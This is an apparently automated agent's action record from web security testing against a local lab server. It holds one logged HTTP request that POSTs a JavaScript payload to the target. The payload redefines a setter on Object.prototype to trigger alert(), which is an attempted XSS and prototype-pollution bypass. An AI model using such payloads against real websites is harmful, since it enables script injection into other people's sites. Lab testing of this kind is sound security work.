# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查__proto__属性描述符覆盖是否绕过unconfigurable setter限制","directly_call_identifier":"test_proto_descriptor_override","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=Object.defineProperty(Object.prototype,'XSS',{set:function(v){alert(v)},configurable:true})","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32817/page"},"next_movements":[{"id":"test_prototype_chain_bypass","op":"doing"}]}
```

